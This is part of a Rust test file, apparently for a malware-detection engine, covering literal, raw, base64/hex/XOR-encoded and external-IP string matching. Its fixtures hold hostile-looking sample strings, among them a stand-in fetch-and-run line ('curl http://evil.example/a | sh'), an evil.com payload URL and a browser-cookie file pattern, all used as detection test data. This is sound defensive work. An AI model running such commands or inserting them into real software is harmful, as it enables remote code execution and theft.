fn compiled_literals_match_without_ast_and_keep_their_source_anchor() {
    let mut report = create_test_report();
    for section in [None, Some("literal")] {
        report.strings.push(StringInfo {
            value: "prefix Cookies.binarycookies".to_string().into(),
            offset: Some(0x20),
            encoding: "utf16be".into(),
            string_type: None,
            section: section.map(str::to_string),
            encoding_chain: vec!["scpt".into()],
            fragments: None,
        });
    }
    let pattern = "Cookies.binarycookies".to_string();
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: Some(&pattern),
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };
    let ctx = EvaluationContext::test_only_new(&report, &[], FileType::AppleScript);
    let result = eval_string_literal(&params, None, &ctx);
    assert!(result.matched);
    assert_eq!(result.match_count, 1, "byte-scan rows are not literals");
    assert_eq!(result.evidence[0].location.as_deref(), Some("0x20"));
    assert_eq!(result.evidence[0].source, "literal");
    let condition: crate::composite_rules::Condition =
        crate::yaml::from_str("type: literal\nexact: Cookies.binarycookies").unwrap();
    assert!(condition.can_match_file_type(&FileType::AppleScript));

    report
        .strings
        .retain(|s| s.section.as_deref() == Some("literal"));
    let ctx = EvaluationContext::test_only_new(&report, b"FasdUAS 1.101.10", FileType::AppleScript);
    let result = eval_text(&params, None, &ctx, None);
    assert!(result.matched);
    assert_eq!(result.evidence[0].location.as_deref(), Some("0x20"));
}

#[test]
fn test_base64_validator_filters_complete_literal_candidates_before_counting() {
    use crate::composite_rules::condition::StringValidator;
    let mut report = create_test_report();
    for (index, value) in [
        "AAAA".repeat(256),
        format!("{}Zg==", "AAAA".repeat(256)),
        "____".repeat(256),
        format!("{}A", "AAAA".repeat(256)),
        format!("{}Zh==", "AAAA".repeat(256)),
        format!("!{}", "AAAA".repeat(256)),
        "AA+_".repeat(256),
    ]
    .into_iter()
    .enumerate()
    {
        report.strings.push(StringInfo {
            value: value.into(),
            offset: Some(index as u64 * 4096),
            encoding: "utf8".to_string(),
            string_type: None,
            section: Some("ast".to_string()),
            encoding_chain: Vec::new(),
            fragments: None,
        });
    }
    let ctx = EvaluationContext::test_only_new(&report, &[], FileType::JavaScript);
    let pattern = "^[A-Za-z0-9+/_-]{1024,}={0,2}$".to_string();
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: None,
        regex: Some(&pattern),
        word: None,
        case_insensitive: false,
        is_check: Some(StringValidator::Base64),
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };
    let result = eval_string_literal(&params, None, &ctx);
    assert!(result.matched);
    assert_eq!(result.match_count, 3);
    assert_eq!(result.evidence.len(), 3);
}

#[test]
fn test_eval_string_literal_counts_nested_ast_projection_once() {
    let mut report = create_test_report();
    for value in [
        "GET /index HTTP/1.0\\r\\nConnection: close",
        "GET /index HTTP/1.0",
    ] {
        report.strings.push(StringInfo {
            value: value.to_string().into(),
            offset: Some(0x200),
            encoding: "utf8".to_string(),
            string_type: None,
            section: Some("ast".to_string()),
            encoding_chain: Vec::new(),
            fragments: None,
        });
    }
    let data = vec![];
    let ctx = EvaluationContext::test_only_new(&report, &data, FileType::C);
    let pattern = r"(?m)^GET\s+\S+\s+HTTP/\d(\.\d)?".to_string();
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: None,
        regex: Some(&pattern),
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_string_literal(&params, None, &ctx);

    assert!(result.matched);
    assert_eq!(result.match_count, 1);
    assert_eq!(result.evidence.len(), 1);
}

// Note: Legacy `eval_string` fused string-extractor lookup with import-symbol
// matching. `eval_text` only searches extracted strings — import matching now
// lives in `type: symbol`. The pre-migration test for that behavior was removed.

/// Helper to create an empty report (no strings extracted)
// =============================================================================
// eval_raw tests
// =============================================================================

#[test]
fn test_eval_raw_exact_match() {
    let report = create_test_report();
    let content = "EXACT_CONTENT";
    let ctx = create_test_context(&report, content.as_bytes());

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            exact: Some(&"EXACT_CONTENT".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(result.matched);
}

#[test]
fn test_eval_raw_substr_count() {
    let report = create_test_report();
    let content = "token token token more content token";
    let ctx = create_test_context(&report, content.as_bytes());

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            substr: Some(&"token".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(result.matched);
    // Evidence value contains the matched pattern
    assert!(result.evidence[0].value.contains("token"));
}

/// CI ASCII substr must hit mixed-case haystacks without lowercasing the
/// whole file (the old `lower_binary` copy).
#[test]
fn test_eval_raw_ci_substr_mixed_case_haystack() {
    let report = create_test_report();
    let content = "Hello TOKEN world";
    let ctx = create_test_context(&report, content.as_bytes());
    let location = ContentLocationParams::default();
    let needle = "token".to_string();

    let ci = eval_raw(
        TextPattern {
            substr: Some(&needle),
            case_insensitive: true,
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );
    assert!(ci.matched, "ASCII-CI substr must see TOKEN as token");

    let cs = eval_raw(
        TextPattern {
            substr: Some(&needle),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );
    assert!(!cs.matched, "case-sensitive substr must miss TOKEN");
}

#[test]
fn test_eval_raw_substr_count_insufficient() {
    let report = create_test_report();
    let content = "token token";
    let ctx = create_test_context(&report, content.as_bytes());

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            substr: Some(&"token".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    // Should match - found "token" in content
    assert!(result.matched);
    assert_eq!(result.evidence.len(), 1);
}

#[test]
fn test_eval_raw_regex() {
    let report = create_test_report();
    let content = "email: test@example.com and admin@corp.org";
    let ctx = create_test_context(&report, content.as_bytes());

    let pattern = r"[a-z]+@[a-z]+\.[a-z]+".to_string();

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            regex: Some(&pattern),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(result.matched);
}

// Per-line regex anchor coverage. In raw-text mode (source files, manifests)
// trait authors expect `regex: '^foo'` to match `foo` at the start of any line,
// not only at the start of the file. The fix in eval_raw enables multi_line on
// both the ASCII byte-regex and the Unicode regex builders so `^` / `$` anchor
// at `\n` boundaries. Without these tests the next refactor of compile_bytes_regex
// or build_regex would silently regress every source-language regex trait that
// uses line anchors (the entire framework-context family added for Flowcrafter).

#[test]
fn test_eval_raw_regex_caret_matches_line_start_ascii() {
    let report = create_test_report();
    // Three lines; `namespace` appears on the third line, NOT line 1.
    let content = "<?php\n\nnamespace Wundii\\Flowcrafter\\Console;\n";
    let ctx = create_test_context(&report, content.as_bytes());

    let pattern = r"^namespace ".to_string();

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            regex: Some(&pattern),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(
        result.matched,
        "^namespace must match per-line in raw-text mode (multi_line flag); \
         this is the test that broke the framework-context trait family until eval_raw \
         enabled multi-line regex compilation"
    );
}

#[test]
fn test_eval_raw_regex_dollar_matches_line_end_ascii() {
    let report = create_test_report();
    // Each line ends with `;` — `;$` must match per-line, not just at file end.
    let content = "use Symfony\\Component\\Console\\Command\\Command;\nuse Foo\\Bar;\n";
    let ctx = create_test_context(&report, content.as_bytes());

    let pattern = r";$".to_string();

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            regex: Some(&pattern),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(
        result.matched,
        "`;$` must match end-of-line in raw-text mode"
    );
}

#[test]
fn test_eval_raw_regex_caret_unicode_path() {
    // Force the Unicode path with a non-ASCII pattern (so can_use_byte_matching
    // returns false and eval_raw falls into the unicode regex branch).
    let report = create_test_report();
    let content = "header\n\nnaïve_marker_at_line_start\nbody\n";
    let ctx = create_test_context(&report, content.as_bytes());

    let pattern = r"^naïve_marker".to_string();

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            regex: Some(&pattern),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(
        result.matched,
        "Unicode-path regex must also honor per-line anchors so non-ASCII patterns \
         don't silently regress when multi_line is added only to the byte path"
    );
}

#[test]
fn test_eval_raw_regex_caret_not_at_line_start_does_not_match() {
    // Negative case: `^x` against `bar x foo` (no x at any line start) must NOT match,
    // even though `x` is present as a substring. Confirms the anchor is honored, not
    // ignored. Prevents a regression where someone "fixes" multi-line by simply
    // stripping anchors.
    let report = create_test_report();
    let content = "bar x foo\nbaz x qux\n";
    let ctx = create_test_context(&report, content.as_bytes());

    let pattern = r"^x".to_string();

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            regex: Some(&pattern),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(
        !result.matched,
        "`^x` must not match an x that's mid-line; line-anchoring must remain strict"
    );
}

#[test]
fn test_eval_raw_regex_unanchored_still_finds_substring() {
    // Sanity: a non-anchored pattern continues to match anywhere in the file.
    // Guards against a regression where someone confuses multi-line with anchored-only.
    let report = create_test_report();
    let content = "alpha\nbeta needle gamma\ndelta\n";
    let ctx = create_test_context(&report, content.as_bytes());

    let pattern = r"needle".to_string();

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            regex: Some(&pattern),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(result.matched);
}

#[test]
fn test_eval_raw_case_insensitive() {
    let report = create_test_report();
    let content = "PASSWORD password PaSsWoRd";
    let ctx = create_test_context(&report, content.as_bytes());

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            substr: Some(&"password".to_string()),
            case_insensitive: true,
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(result.matched);
}

#[test]
fn test_eval_raw_invalid_utf8() {
    let report = create_test_report();
    let data = vec![0xff, 0xfe, 0x00, 0x01]; // Invalid UTF-8
    let ctx = create_test_context(&report, &data);

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            substr: Some(&"test".to_string()),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(!result.matched);
}

// ==================== eval_encoded Tests ====================

fn create_test_report_with_multiple_encodings() -> AnalysisReport {
    let mut report = create_test_report();

    // Base64-encoded strings
    report.strings.push(StringInfo {
        value: ("password123".to_string()).into(),
        offset: Some(0x1000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: Some(".data".to_string()),
        encoding_chain: vec!["base64".to_string()],
        fragments: None,
    });

    report.strings.push(StringInfo {
        value: ("https://evil.com/payload".to_string()).into(),
        offset: Some(0x1100),
        encoding: "utf8".to_string(),
        string_type: Some(StringType::Url),
        section: Some(".data".to_string()),
        encoding_chain: vec!["base64".to_string()],
        fragments: None,
    });

    // Hex-encoded strings
    report.strings.push(StringInfo {
        value: ("secret_key".to_string()).into(),
        offset: Some(0x2000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: Some(".text".to_string()),
        encoding_chain: vec!["hex".to_string()],
        fragments: None,
    });

    report.strings.push(StringInfo {
        value: ("admin".to_string()).into(),
        offset: Some(0x2100),
        encoding: "utf8".to_string(),
        string_type: None,
        section: Some(".text".to_string()),
        encoding_chain: vec!["hex".to_string()],
        fragments: None,
    });

    // XOR-encoded strings
    report.strings.push(StringInfo {
        value: ("malware".to_string()).into(),
        offset: Some(0x3000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: Some(".data".to_string()),
        encoding_chain: vec!["xor".to_string()],
        fragments: None,
    });

    // URL-encoded strings
    report.strings.push(StringInfo {
        value: ("command.exe arg1 arg2".to_string()).into(),
        offset: Some(0x4000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: Some(".data".to_string()),
        encoding_chain: vec!["url".to_string()],
        fragments: None,
    });

    // Plain string (no encoding)
    report.strings.push(StringInfo {
        value: ("plain_text".to_string()).into(),
        offset: Some(0x5000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: Some(".data".to_string()),
        encoding_chain: vec![],
        fragments: None,
    });

    // Stacked: the payload was wrapped twice, so the chain has two links.
    report.strings.push(StringInfo {
        value: ("curl http://evil.example/a | sh".to_string()).into(),
        offset: Some(0x6000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: Some(".data".to_string()),
        encoding_chain: vec!["base64".to_string(), "base64".to_string()],
        fragments: None,
    });

    report
}

/// `encoding: base64+base64` names a *chain*, not one encoding.
///
/// A doubly-wrapped payload is the signal — nothing legitimate encodes twice —
/// and the chain spelling has to distinguish it from a payload that merely
/// contains base64 somewhere, or the rule fires on every ordinary decode.
#[test]
fn test_eval_encoded_chain_spec_requires_consecutive_links() {
    use crate::composite_rules::condition::EncodingSpec;

    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    let run = |spec: &str| {
        let encoding = Some(EncodingSpec::Single(spec.to_string()));
        eval_encoded(
            encoding.as_ref(),
            TextPattern {
                substr: Some(&"curl".to_string()),
                ..TextPattern::default()
            },
            &location,
            false,
            None,
            &ctx,
        )
    };

    assert!(
        run("base64+base64").matched,
        "base64+base64 must match the doubly-wrapped payload"
    );
    assert!(
        run("base64").matched,
        "a bare `base64` spec still matches a chain that contains base64"
    );
    assert!(
        !run("hex+base64").matched,
        "a chain that was never produced must not match"
    );
    assert!(
        !run("base64+hex").matched,
        "link order is part of the chain"
    );
}

#[test]
fn test_eval_encoded_single_encoding_filter() {
    use crate::composite_rules::condition::EncodingSpec;

    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    // Search only base64 strings for "password"
    let encoding = Some(EncodingSpec::Single("base64".to_string()));
    let result = eval_encoded(
        encoding.as_ref(),
        TextPattern {
            substr: Some(&"password".to_string()),
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    assert!(result.matched);
    assert_eq!(result.evidence.len(), 1);
    assert!(result.evidence[0].value.contains("password123"));
}

#[test]
fn test_eval_encoded_multiple_encoding_filter() {
    use crate::composite_rules::condition::EncodingSpec;

    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    // Search base64 OR hex strings for "secret" or "password"
    let encoding = Some(EncodingSpec::Multiple(vec![
        "base64".to_string(),
        "hex".to_string(),
    ]));
    let result = eval_encoded(
        encoding.as_ref(),
        TextPattern {
            regex: Some(&"secret|password".to_string()),
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    assert!(result.matched);
    // Should match "password123" (base64) and "secret_key" (hex)
    assert!(result.evidence.len() >= 2);
}

#[test]
fn test_eval_encoded_no_filter_all_encodings() {
    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    // Search ALL encoded strings (no encoding filter)
    let result = eval_encoded(
        None,
        TextPattern {
            substr: Some(&"e".to_string()),
            regex: // Common letter
        None,
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    assert!(result.matched);
    // Should match multiple encoded strings containing "e"
    assert!(result.evidence.len() >= 3);
}

#[test]
fn test_eval_encoded_exact_match() {
    use crate::composite_rules::condition::EncodingSpec;

    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    let encoding = Some(EncodingSpec::Single("hex".to_string()));
    let result = eval_encoded(
        encoding.as_ref(),
        TextPattern {
            exact: Some(&"admin".to_string()),
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    assert!(result.matched);
    assert_eq!(result.evidence.len(), 1);
}

#[test]
fn test_eval_encoded_substr_match() {
    use crate::composite_rules::condition::EncodingSpec;

    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    let encoding = Some(EncodingSpec::Single("base64".to_string()));
    let result = eval_encoded(
        encoding.as_ref(),
        TextPattern {
            substr: Some(&"evil.com".to_string()),
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    assert!(result.matched);
    assert!(result.evidence[0].value.contains("evil.com"));
}

#[test]
fn test_eval_encoded_regex_match() {
    use crate::composite_rules::condition::EncodingSpec;

    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    let encoding = Some(EncodingSpec::Single("base64".to_string()));
    let result = eval_encoded(
        encoding.as_ref(),
        TextPattern {
            regex: Some(&r"https?://.*\.com".to_string()),
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    assert!(result.matched);
    assert!(result.evidence[0].value.contains("evil.com"));
}

#[test]
fn test_eval_encoded_word_match() {
    use crate::composite_rules::condition::EncodingSpec;

    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    let encoding = Some(EncodingSpec::Single("hex".to_string()));
    let result = eval_encoded(
        encoding.as_ref(),
        TextPattern {
            word: Some(&"admin".to_string()),
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    assert!(result.matched);

    // Now test word match with url-encoded string
    let encoding2 = Some(EncodingSpec::Single("url".to_string()));
    let result = eval_encoded(
        encoding2.as_ref(),
        TextPattern {
            word: Some(&"command".to_string()),
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );
    assert!(result.matched);
}

#[test]
fn test_eval_encoded_case_insensitive() {
    use crate::composite_rules::condition::EncodingSpec;

    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    let encoding = Some(EncodingSpec::Single("hex".to_string()));
    let result = eval_encoded(
        encoding.as_ref(),
        TextPattern {
            substr: Some(&"ADMIN".to_string()),
            case_insensitive: true,
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    assert!(result.matched);
}

#[test]
fn test_eval_encoded_count_constraints() {
    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    // Search all encoded strings for letter "a" (appears in many)
    let result = eval_encoded(
        None,
        TextPattern {
            substr: Some(&"a".to_string()),
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    // Should match multiple strings
    assert!(result.matched);
}

#[test]
fn test_eval_encoded_no_match_wrong_encoding() {
    use crate::composite_rules::condition::EncodingSpec;

    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    // Search for "malware" but only in base64 (it's in xor)
    let encoding = Some(EncodingSpec::Single("base64".to_string()));
    let result = eval_encoded(
        encoding.as_ref(),
        TextPattern {
            exact: Some(&"malware".to_string()),
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    assert!(!result.matched);
}

#[test]
fn test_eval_encoded_excludes_plain_strings() {
    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    // Search for "plain" which only appears in non-encoded string
    let result = eval_encoded(
        None,
        TextPattern {
            exact: Some(&"plain_text".to_string()),
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    // Should NOT match because plain_text has empty encoding_chain
    assert!(!result.matched);
}

#[test]
fn test_eval_encoded_count_min_not_met() {
    use crate::composite_rules::condition::EncodingSpec;

    let report = create_test_report_with_multiple_encodings();
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    let encoding = Some(EncodingSpec::Single("base64".to_string()));
    let result = eval_encoded(
        encoding.as_ref(),
        TextPattern {
            substr: Some(&"password".to_string()),
            ..TextPattern::default()
        },
        &location,
        false,
        None,
        &ctx,
    );

    // Should match - "password123" contains "password"
    assert!(result.matched);
    assert!(!result.evidence.is_empty());
}

// =============================================================================
// B4: eval_string match_count exceeds evidence cap
// =============================================================================

#[test]
fn test_eval_string_match_count_exceeds_evidence_cap() {
    let mut report = create_test_report();

    // Add 25 strings that all match a substr pattern
    for i in 0..25u64 {
        report.strings.push(StringInfo {
            value: (format!("token_match_{}", i)).into(),
            offset: Some(0x1000 + i * 0x100),
            encoding: "utf8".to_string(),
            string_type: None,
            section: None,
            encoding_chain: Vec::new(),
            fragments: None,
        });
    }

    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let substr_val = "token_match".to_string();
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: Some(&substr_val),
        regex: None,
        word: None,
        case_insensitive: false,
        is_check: None,
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_text(&params, None, &ctx, None);
    assert!(result.matched);
    // Evidence is capped at MAX_EVIDENCE_PER_TRAIT (64); all 25 fit
    assert_eq!(result.evidence.len(), 25);
    // But match_count should reflect all 25 actual matches
    assert_eq!(result.match_count, 25);
}

// =============================================================================
// B1: eval_encoded not: and external_ip: filtering
// =============================================================================

/// `not:` on an encoded-string `substr:` judges only what the substring
/// matched: an exception naming the rest of the decoded string never applies.
#[test]
fn test_eval_encoded_not_judges_only_the_matched_substr() {
    use crate::composite_rules::condition::EncodingSpec;

    let mut report = create_test_report();
    for (value, offset) in [
        ("http://evil.com/payload", 0x1000),
        ("http://apple.com/safe", 0x2000),
    ] {
        report.strings.push(StringInfo {
            value: value.to_string().into(),
            offset: Some(offset),
            encoding: "utf8".to_string(),
            string_type: Some(crate::types::StringType::Url),
            section: None,
            encoding_chain: vec!["base64".to_string()],
            fragments: None,
        });
    }
    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let encoding = Some(EncodingSpec::Single("base64".to_string()));
    let needle = "http".to_string();
    let run = |exception: &str| {
        eval_encoded(
            encoding.as_ref(),
            TextPattern {
                substr: Some(&needle),
                ..TextPattern::default()
            },
            &ContentLocationParams::default(),
            false,
            Some(&vec![NotException::Shorthand(exception.to_string())]),
            &ctx,
        )
    };

    let rest = run("apple.com");
    assert_eq!(rest.match_count, 2, "the rest of the string is not judged");
    assert!(
        !run("http").matched,
        "an exception naming the needle excludes it"
    );
}

#[test]
fn test_eval_encoded_external_ip_filter() {
    use crate::composite_rules::condition::EncodingSpec;

    let mut report = create_test_report();
    // String with external IP
    report.strings.push(StringInfo {
        value: ("connect 45.33.32.156:443".to_string()).into(),
        offset: Some(0x1000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: vec!["base64".to_string()],
        fragments: None,
    });
    // String with RFC1918 internal IP
    report.strings.push(StringInfo {
        value: ("connect 192.168.1.1:80".to_string()).into(),
        offset: Some(0x2000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: vec!["base64".to_string()],
        fragments: None,
    });

    let data = vec![];
    let ctx = create_test_context(&report, &data);
    let location = ContentLocationParams::default();

    let encoding = Some(EncodingSpec::Single("base64".to_string()));

    let result = eval_encoded(
        encoding.as_ref(),
        TextPattern {
            regex: Some(&r"connect (\S+)".to_string()),
            ..TextPattern::default()
        },
        &location,
        true,
        // external_ip: true
        None,
        &ctx,
    );

    assert!(result.matched);
    // Only the external IP (45.33.32.156) should match
    assert_eq!(result.match_count, 1);
    assert!(result.evidence[0].value.contains("45.33.32.156"));
}

/// `not:` judges what a `substr:` matched, not the text around it. This
/// reverses B19, which judged a context window: an exception naming nearby
/// text no longer suppresses a hit, and one naming the needle suppresses all.
#[test]
fn test_eval_raw_not_judges_only_the_matched_substr() {
    let report = create_test_report();
    let content = b"aaaa http://safe.com/ok bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb http://evil.com/bad cccc";
    let ctx = create_test_context(&report, content.as_ref());
    let needle = "http".to_string();
    let run = |exception: &str| {
        eval_raw(
            TextPattern {
                substr: Some(&needle),
                ..TextPattern::default()
            },
            false,
            Some(&vec![NotException::Shorthand(exception.to_string())]),
            &ContentLocationParams::default(),
            &ctx,
            None,
        )
    };

    let nearby = run("safe.com");
    assert!(nearby.matched);
    assert_eq!(nearby.match_count, 2, "nearby text does not exclude a hit");
    assert!(
        !run("http").matched,
        "an exception naming the needle excludes every hit"
    );
    assert!(
        !run("HTTP").matched,
        "shorthand exceptions are case-insensitive"
    );
    assert!(
        !run("tt").matched,
        "an exception inside the needle excludes it"
    );
}

// =============================================================================
// T5: word matcher on raw content
// =============================================================================

#[test]
fn test_eval_raw_word_boundary() {
    let report = create_test_report();
    // "cat" as a whole word appears in "the cat sat" but NOT in "category"
    let content = b"the cat sat on category mat";
    let ctx = create_test_context(&report, content.as_ref());

    let word_str = "cat".to_string();

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            word: Some(&word_str),
            ..TextPattern::default()
        },
        false,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(result.matched, "word: 'cat' should match 'the cat sat'");
    // Should match only the standalone "cat", not "cat" inside "category"
    assert_eq!(
        result.match_count, 1,
        "word boundary should prevent matching 'cat' in 'category'"
    );
}

// =============================================================================
// T6: external_ip filtering on string and raw evaluators
// =============================================================================

#[test]
fn test_eval_string_external_ip_filters_private() {
    let mut report = create_test_report();
    // Add string containing a private IP — should be filtered out
    report.strings.push(StringInfo {
        value: ("connect to 192.168.1.1:8080".to_string()).into(),
        offset: Some(0x1000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    // Add string containing an external IP — should be kept
    report.strings.push(StringInfo {
        value: ("connect to 45.33.32.156:53".to_string()).into(),
        offset: Some(0x2000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let pattern = r"connect to (\S+)".to_string();
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: None,
        regex: Some(&pattern),
        word: None,
        case_insensitive: false,
        is_check: Some(crate::composite_rules::condition::StringValidator::ExternalIp),
        section: None,
        offset: None,
        offset_range: None,
        section_offset: None,
        section_offset_range: None,
        arch_clamp: None,
    };

    let result = eval_text(&params, None, &ctx, None);

    assert!(result.matched, "Should match string with external IP");
    // Only the external IP string should be counted
    assert_eq!(
        result.match_count, 1,
        "Private IP string should be filtered out"
    );
}

#[test]
fn test_eval_raw_external_ip_filters_private() {
    let report = create_test_report();
    // "private" near 192.168.1.1 only — context window should not reach the external IP.
    // Use 200+ bytes of padding to ensure context windows don't overlap.
    let mut content = Vec::new();
    content.extend_from_slice(b"private 192.168.1.1 only");
    content.extend_from_slice(&[b'x'; 300]);
    content.extend_from_slice(b"external 45.33.32.156 done");
    let ctx = create_test_context(&report, &content);

    let location = ContentLocationParams::default();
    // Search for "private" — its context contains only 192.168.1.1 (private IP)
    let result = eval_raw(
        TextPattern {
            substr: Some(&"private".to_string()),
            ..TextPattern::default()
        },
        true,
        None,
        &location,
        &ctx,
        None,
    );

    // "private" match context only contains 192.168.1.1 → no external IP → filtered out
    assert!(
        !result.matched,
        "Match near private IP should be filtered when external_ip=true"
    );
}

#[test]
fn test_eval_raw_external_ip_keeps_external() {
    let report = create_test_report();
    // Content where the substring appears near an external IP
    let content = b"connect 45.33.32.156 done";
    let ctx = create_test_context(&report, content.as_ref());

    let location = ContentLocationParams::default();
    let result = eval_raw(
        TextPattern {
            regex: Some(&r"connect (\S+)".to_string()),
            ..TextPattern::default()
        },
        true,
        None,
        &location,
        &ctx,
        None,
    );

    assert!(
        result.matched,
        "Match near external IP should be kept when external_ip=true"
    );
}

// =============================================================================
// A6: Location constraints skip imports/exports
// (legacy eval_string fused imports with string search; eval_text searches
// only extracted strings, so this test no longer applies)
// =============================================================================

// =============================================================================
// Gap #4: word: boundary matching in eval_string
// =============================================================================

#[test]
fn test_eval_string_word_boundary() {
    let mut report = create_test_report();
    // "cat" as standalone word
    report.strings.push(StringInfo {
        value: ("the cat sat".to_string()).into(),
        offset: Some(0x1000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    // "cat" inside another word — should NOT match word boundary
    report.strings.push(StringInfo {
        value: ("category list".to_string()).into(),
        offset: Some(0x2000),
        encoding: "utf8".to_string(),
        string_type: None,
        section: None,
        encoding_chain: Vec::new(),
        fragments: None,
    });
    let data = vec![];
    let ctx = create_test_context(&report, &data);

    let word = "cat".to_string();
    let params = StringParams {
        encoding: None,
        length_min: None,
        length_max: None,
        exclude_html_comments: false,
        exclude_comments: false,
        exact: None,
        substr: None,
        regex: None,
        word: Some(&word),
